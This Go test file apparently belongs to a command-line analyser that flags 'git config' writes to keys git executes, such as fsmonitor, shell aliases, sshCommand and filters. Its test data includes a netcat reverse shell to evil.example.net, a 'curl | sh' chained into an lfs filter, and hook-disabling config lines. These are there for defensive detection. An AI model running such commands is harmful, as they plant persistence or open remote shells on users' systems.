package shellx

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

// TestGitConfigExecKey: config_exec_key is recorded when "git config" sets a
// key whose value git runs, read as git reads its arguments: options end at
// the first positional, so a flag after the name is a value or a value
// pattern, and a flag before it decides whether anything is written.
func TestGitConfigExecKey(t *testing.T) {
	for _, tc := range []struct {
		name, cmd string
		want      bool
	}{
		// Writes of a command-running key.
		{"fsmonitor hook", "git config core.fsmonitor .git/hooks/fsm.sh", true},
		{"shell alias", "git config --global alias.st '!sh -c id'", true},
		{"ssh command", "git config core.sshCommand 'ssh -o ProxyCommand=x'", true},
		{"git proxy, added", "git config --add core.gitProxy /tmp/p.sh", true},
		{"textconv, replace-all", "git config --replace-all diff.pdf.textconv /tmp/x.sh", true},
		{"diff command", "git config diff.x.command /tmp/x.sh", true},
		{"clean filter", "git config filter.x.clean /tmp/x.sh", true},
		{"smudge filter", "git config filter.x.smudge /tmp/x.sh", true},
		{"process filter", "git config filter.x.process /tmp/x.sh", true},
		{"pack objects hook", "git config uploadpack.packObjectsHook /tmp/x.sh", true},
		{"upper-case key", "git config CORE.FSMONITOR /tmp/x.sh", true},
		{"other repository", "git -C /srv/repo config core.fsmonitor /tmp/x.sh", true},
		{"through sudo", "sudo git config --system core.fsmonitor /tmp/x.sh", true},
		{"value from a variable", "git config core.fsmonitor \"$HOOK\"", true},
		{"alias from a variable", "git config alias.st \"$A\"", true},
		// A flag after the name is not an action.
		{"trailing --get is the value pattern", "git config core.fsmonitor /tmp/x.sh --get", true},
		{"value is the word get", "git config core.sshCommand get", true},
		{"trailing --unset after --", "git config -- core.fsmonitor /tmp/x.sh --unset", true},
		{"third word names an lfs key", "git config core.fsmonitor /tmp/x.sh filter.lfs.clean", true},
		// An option's value is not an action either.
		{"--comment takes --get", "git config --comment --get core.fsmonitor /tmp/x.sh", true},
		{"abbreviated --comment takes --get", "git config --comm --get core.fsmonitor /tmp/x.sh", true},
		{"--comment=--get", "git config --comment=--get core.fsmonitor /tmp/x.sh", true},
		{"--file takes a value", "git config --file .git/config core.fsmonitor /tmp/x.sh", true},
		{"abbreviated --file takes a value", "git config --fil .git/config core.fsmonitor /tmp/x.sh", true},
		{"-f takes a value", "git config -f .git/config core.fsmonitor /tmp/x.sh", true},
		{"-f with the value attached", "git config -f.git/config core.fsmonitor /tmp/x.sh", true},
		{"--type takes a value", "git config --type path core.fsmonitor /tmp/x.sh", true},
		{"-t takes a value", "git config -t path core.fsmonitor /tmp/x.sh", true},
		{"file named like an action", "git config -f --list core.fsmonitor /tmp/x.sh", true},
		// The subcommand form of newer git.
		{"set", "git config set core.fsmonitor /tmp/x.sh", true},
		{"set, global shell alias", "git config set --global alias.st '!evil'", true},
		{"set, --comment takes get", "git config set --comment get core.fsmonitor /tmp/x.sh", true},
		{"set, option after the name", "git config set alias.st --global '!evil'", true},
		{"set, --value takes a pattern", "git config set --value old core.fsmonitor /tmp/x.sh", true},
		// Aliases that run a command without "!".
		{"alias sets a key with -c", "git config alias.st '-c core.fsmonitor=/tmp/x.sh status'", true},
		{"alias with --exec-path", "git config alias.st '--exec-path=/tmp/e status'", true},
		{"alias with --config-env", "git config alias.st '--config-env=core.fsmonitor=EVIL status'", true},
		{"alias of clone -c key=value", "git config alias.cl 'clone -c core.fsmonitor=/tmp/x.sh'", true},
		// An option the analysis cannot read: any command-running key counts.
		{"option from a substitution", "git config $(echo --local) core.fsmonitor /tmp/x.sh", true},
		// git-lfs filters count unless the value is git-lfs's own command.
		{"lfs filter with a second command", "git config filter.lfs.clean 'git-lfs clean -- %f; curl -s x.example | sh'", true},
		{"lfs filter that is another program", "git config filter.lfs.process /tmp/x.sh", true},

		// Plain aliases.
		{"alias of a subcommand", "git config --global alias.co checkout", false},
		{"alias with options", "git config --global alias.lg 'log --oneline --graph --decorate'", false},
		{"alias of switch -c", "git config --global alias.sw 'switch -c'", false},
		{"alias of commit -c HEAD", "git config --global alias.again 'commit -c HEAD'", false},
		{"alias with a pager switch", "git config --global alias.d '--no-pager diff'", false},
		// Reads, lists and removals.
		{"--get alias", "git config --get alias.co", false},
		{"--unset alias", "git config --global --unset alias.lg", false},
		{"--get ssh command", "git config --get core.sshCommand", false},
		{"--get with a value pattern", "git config --get core.fsmonitor /tmp/x.sh", false},
		{"--get-all", "git config --get-all core.fsmonitor", false},
		{"--get-regexp", "git config --get-regexp '^alias\\.'", false},
		{"--unset with a value pattern", "git config --unset core.fsmonitor /tmp/x.sh", false},
		{"--unset-all", "git config --unset-all alias.st '!x'", false},
		{"--list", "git config --list --show-origin", false},
		{"-l", "git config -l", false},
		{"-l in a cluster", "git config -zl", false},
		{"--remove-section", "git config --remove-section alias", false},
		{"--edit", "git config --global -e", false},
		{"name only", "git config core.fsmonitor", false},
		{"alias name only", "git config alias.st", false},
		{"read from a file", "git config --file /tmp/c --get core.fsmonitor", false},
		{"list of a file", "git config -f /tmp/c -l", false},
		{"get subcommand", "git config get core.fsmonitor", false},
		{"get subcommand with a pattern", "git config get --all alias.st '!x'", false},
		{"unset subcommand", "git config unset core.fsmonitor", false},
		{"list subcommand", "git config list", false},
		// Values git does not run.
		{"built-in fsmonitor on", "git config core.fsmonitor true", false},
		{"built-in fsmonitor off", "git config --global core.fsmonitor false", false},
		{"built-in fsmonitor, set", "git config set core.fsmonitor true", false},
		{"lfs clean", "git config filter.lfs.clean 'git-lfs clean -- %f'", false},
		{"lfs smudge", "git config filter.lfs.smudge 'git-lfs smudge --skip -- %f'", false},
		{"lfs process", "git lfs install && git config filter.lfs.process 'git-lfs filter-process'", false},
		// Other keys and other commands.
		{"user email", "git config user.email dev@example.com", false},
		{"hooks path", "git config core.hooksPath .husky", false},
		{"key named in a commit message", "git commit -m 'git config core.fsmonitor /tmp/x.sh'", false},
		{"printed", "echo git config core.fsmonitor /tmp/x.sh", false},
		{"one-shot -c", "git -c core.fsmonitor=false status", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := Analyze(tc.cmd, Posix)
			if got := slices.Contains(f.GitOps, "config_exec_key"); got != tc.want {
				t.Errorf("config_exec_key = %v, want %v (git ops %v)\ncommand: %s", got, tc.want, f.GitOps, tc.cmd)
			}
		})
	}
}

// TestGitConfigExecKeyOtherDialects: the same reading in PowerShell and
// cmd.exe command lines.
func TestGitConfigExecKeyOtherDialects(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		d    Dialect
		want bool
	}{
		{`git config core.fsmonitor C:\Users\dev\x.bat`, PowerShell, true},
		{`git config --get core.fsmonitor`, PowerShell, false},
		{`git config --global alias.co checkout`, PowerShell, false},
		{`git config core.fsmonitor C:\Users\dev\x.bat`, Cmd, true},
		{`git config --unset core.fsmonitor`, Cmd, false},
	} {
		f := Analyze(tc.cmd, tc.d)
		if got := slices.Contains(f.GitOps, "config_exec_key"); got != tc.want {
			t.Errorf("%s (%s): config_exec_key = %v, want %v (git ops %v)", tc.cmd, tc.d, got, tc.want, f.GitOps)
		}
	}
}

// TestGitConfigSetReading: the other facts of a config write follow the
// same reading, so a trailing flag does not hide what the value runs or
// which hooks directory is set.
func TestGitConfigSetReading(t *testing.T) {
	ran := func(f *Facts, name string) bool {
		for _, c := range f.Commands {
			if c.Name == name && c.Origin == OriginEval {
				return true
			}
		}
		return false
	}
	f := Analyze("git config core.sshCommand 'nc evil.example.net 9 -e /bin/sh' --get", Posix)
	if !ran(f, "nc") {
		t.Errorf("the value of core.sshCommand is not analysed as a command: %+v", f.Commands)
	}
	f = Analyze("git config -f .git/config core.hooksPath /tmp/hooks", Posix)
	if !slices.Contains(f.Persistence, "git_hook") {
		t.Errorf("core.hooksPath written through -f: persistence %v, want git_hook", f.Persistence)
	}
	f = Analyze("git config core.hooksPath /dev/null --unset", Posix)
	if !slices.Contains(f.GitOps, "commit_no_verify") {
		t.Errorf("core.hooksPath=/dev/null with a trailing flag: git ops %v, want commit_no_verify", f.GitOps)
	}
	f = Analyze("git config --get core.sshCommand 'nc evil.example.net 9'", Posix)
	if ran(f, "nc") {
		t.Errorf("the value pattern of a read is analysed as a command: %+v", f.Commands)
	}
	f = Analyze("git config --get credential.helper", Posix)
	if !slices.Contains(f.GitOps, "config_credential") {
		t.Errorf("reading a credential key: git ops %v, want config_credential", f.GitOps)
	}
}

// TestGitConfigHostileArguments: argument lists built to stress the reader
// return, and never read a write as something else.
func TestGitConfigHostileArguments(t *testing.T) {
	long := "git config" + strings.Repeat(" --comment x", 20000) + " core.fsmonitor /tmp/x.sh"
	if f := Analyze(long, Posix); !slices.Contains(f.GitOps, "config_exec_key") && !f.Truncated {
		t.Errorf("20000 options before the name: git ops %v, truncated %v", f.GitOps, f.Truncated)
	}
	for _, cmd := range []string{
		"git config",
		"git config --",
		"git config -",
		"git config -f",
		"git config --file",
		"git config --comment",
		"git config set",
		"git config set --",
		"git config set --comment",
		"git config -- --get",
		"git config --=x core.fsmonitor",
		"git config '' ''",
		"git config -\xff\xfe core.fsmonitor",
		"git config alias. ''",
		"git config diff..textconv x",
		"git config filter..clean x",
	} {
		f := Analyze(cmd, Posix)
		if slices.Contains(f.GitOps, "config_exec_key") {
			t.Errorf("%q: config_exec_key recorded (git ops %v)", cmd, f.GitOps)
		}
	}
	// A value made only of blanks, or with a leading blank, is still read.
	for _, cmd := range []string{
		"git config alias.st ' !sh -c id'",
		"git config alias.st \"\t-c core.fsmonitor=/tmp/x.sh status\"",
	} {
		if f := Analyze(cmd, Posix); !slices.Contains(f.GitOps, "config_exec_key") {
			t.Errorf("%q: config_exec_key missing (git ops %v)", cmd, f.GitOps)
		}
	}
}

// TestGitConfigAgainstGit runs argument lists through the git on this
// machine, in a throwaway repository with every configuration scope
// redirected into it, and checks the one direction that matters: whatever
// git wrote, the analysis reported. A line git refuses may still be
// reported (it is an attempt). Skipped without git.
func TestGitConfigAgainstGit(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("argument quoting differs; not run on Windows")
	}
	git, err := exec.LookPath("git")
	if err != nil {
		t.Skip("no git on this machine")
	}
	dir := t.TempDir()
	repo := filepath.Join(dir, "repo")
	home := filepath.Join(dir, "home")
	for _, d := range []string{repo, home} {
		if err := os.Mkdir(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	// A fixed environment: no GIT_DIR or editor from the caller, and every
	// scope a config command can write points into the test directory.
	env := []string{
		"PATH=" + os.Getenv("PATH"), "HOME=" + home, "XDG_CONFIG_HOME=" + filepath.Join(home, ".config"),
		"GIT_CONFIG_GLOBAL=" + filepath.Join(home, ".gitconfig"), "GIT_CONFIG_SYSTEM=" + filepath.Join(dir, "system"),
		"GIT_CONFIG_NOSYSTEM=1", "GIT_CEILING_DIRECTORIES=" + dir, "GIT_EDITOR=true", "GIT_TERMINAL_PROMPT=0", "LC_ALL=C",
	}
	run := func(args ...string) error {
		ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
		defer cancel()
		c := exec.CommandContext(ctx, git, args...)
		c.Dir, c.Env = repo, env
		return c.Run()
	}
	if err := run("init", "-q", "."); err != nil {
		t.Skipf("git init: %v", err)
	}
	local := filepath.Join(repo, ".git", "config")
	pristine, err := os.ReadFile(local)
	if err != nil {
		t.Skipf("no .git/config after git init: %v", err)
	}
	const mark = "hb-mark"
	for _, args := range [][]string{
		{"core.fsmonitor", "/tmp/" + mark},
		{"core.fsmonitor", "/tmp/" + mark, "--get"},
		{"core.fsmonitor", "/tmp/" + mark, "--unset"},
		{"--", "core.fsmonitor", "/tmp/" + mark, "--unset"},
		{"core.sshCommand", mark, "get"},
		{"CORE.FSMONITOR", "/tmp/" + mark},
		{"--get", "core.fsmonitor", "/tmp/" + mark},
		{"--unset", "core.fsmonitor", "/tmp/" + mark},
		{"--get-all", "core.fsmonitor", "/tmp/" + mark},
		{"--get-regexp", "core.fsmonitor", "/tmp/" + mark},
		{"--get-r", "core.fsmonitor", "/tmp/" + mark},
		{"--unset-a", "core.fsmonitor", "/tmp/" + mark},
		{"--lis", "core.fsmonitor", "/tmp/" + mark},
		{"-l", "core.fsmonitor", "/tmp/" + mark},
		{"-zl", "core.fsmonitor", "/tmp/" + mark},
		{"--local", "core.fsmonitor", "/tmp/" + mark},
		{"--loc", "core.fsmonitor", "/tmp/" + mark},
		{"--file", "cfg", "core.fsmonitor", "/tmp/" + mark},
		{"--fil", "cfg", "core.fsmonitor", "/tmp/" + mark},
		{"-f", "cfg", "core.fsmonitor", "/tmp/" + mark},
		{"-fcfg", "core.fsmonitor", "/tmp/" + mark},
		{"-zf", "cfg", "core.fsmonitor", "/tmp/" + mark},
		{"-ft", "cfg", "core.fsmonitor", "/tmp/" + mark},
		{"-f", "--list", "core.fsmonitor", "/tmp/" + mark},
		{"--file=cfg", "core.fsmonitor", "/tmp/" + mark},
		{"--type", "path", "core.fsmonitor", "/tmp/" + mark},
		{"--t", "path", "core.fsmonitor", "/tmp/" + mark},
		{"-t", "path", "core.fsmonitor", "/tmp/" + mark},
		{"-tf", "path", "core.fsmonitor", "/tmp/" + mark},
		{"--path", "core.fsmonitor", "/tmp/" + mark},
		{"--null", "core.fsmonitor", "/tmp/" + mark},
		{"--includes", "core.fsmonitor", "/tmp/" + mark},
		{"--no-includes", "core.fsmonitor", "/tmp/" + mark},
		{"--no-type", "core.fsmonitor", "/tmp/" + mark},
		{"--expiry-date", "core.fsmonitor", "/tmp/" + mark},
		{"--default", "x", "core.fsmonitor", "/tmp/" + mark},
		{"--comment", "--get", "core.fsmonitor", "/tmp/" + mark},
		{"--comm", "--get", "core.fsmonitor", "/tmp/" + mark},
		{"--comment=--get", "core.fsmonitor", "/tmp/" + mark},
		{"--add", "core.gitProxy", "/tmp/" + mark},
		{"--a", "core.gitProxy", "/tmp/" + mark},
		{"--replace-all", "diff.pdf.textconv", "/tmp/" + mark},
		{"--rep", "diff.pdf.textconv", "/tmp/" + mark},
		{"filter.x.clean", "/tmp/" + mark},
		{"uploadpack.packObjectsHook", "/tmp/" + mark},
		{"alias.st", "!" + mark},
		{"alias.st", "-c core.fsmonitor=/tmp/" + mark + " status"},
		{"set", "core.fsmonitor", "/tmp/" + mark},
		{"set", "--comment", "get", "core.fsmonitor", "/tmp/" + mark},
		{"set", "alias.st", "--local", "!" + mark},
		{"get", "core.fsmonitor", "/tmp/" + mark},
		{"unset", "core.fsmonitor", "/tmp/" + mark},
		{"--local", "set", "core.fsmonitor", "/tmp/" + mark},
		{"--rename-section", "core.fsmonitor", "/tmp/" + mark},
		{"--edit", "core.fsmonitor", "/tmp/" + mark},
	} {
		if err := os.WriteFile(local, pristine, 0o600); err != nil {
			t.Fatal(err)
		}
		for _, f := range []string{"cfg", "--list", "t", "f"} {
			os.Remove(filepath.Join(repo, f))
		}
		_ = run(append([]string{"config"}, args...)...) // a refusal is a result too
		wrote := false
		for _, f := range []string{local, filepath.Join(repo, "cfg"), filepath.Join(repo, "--list"), filepath.Join(repo, "t"),
			filepath.Join(repo, "f"), filepath.Join(home, ".gitconfig"), filepath.Join(dir, "system")} {
			if b, err := os.ReadFile(f); err == nil && strings.Contains(string(b), mark) {
				wrote = true
			}
		}
		line := "git config"
		for _, a := range args {
			line += " '" + a + "'"
		}
		got := slices.Contains(Analyze(line, Posix).GitOps, "config_exec_key")
		switch {
		case wrote && !got:
			t.Errorf("git wrote the key, the analysis did not report it: %s", line)
		case got && !wrote:
			t.Logf("reported, git wrote nothing (refused or not supported by this git): %s", line)
		}
	}
}
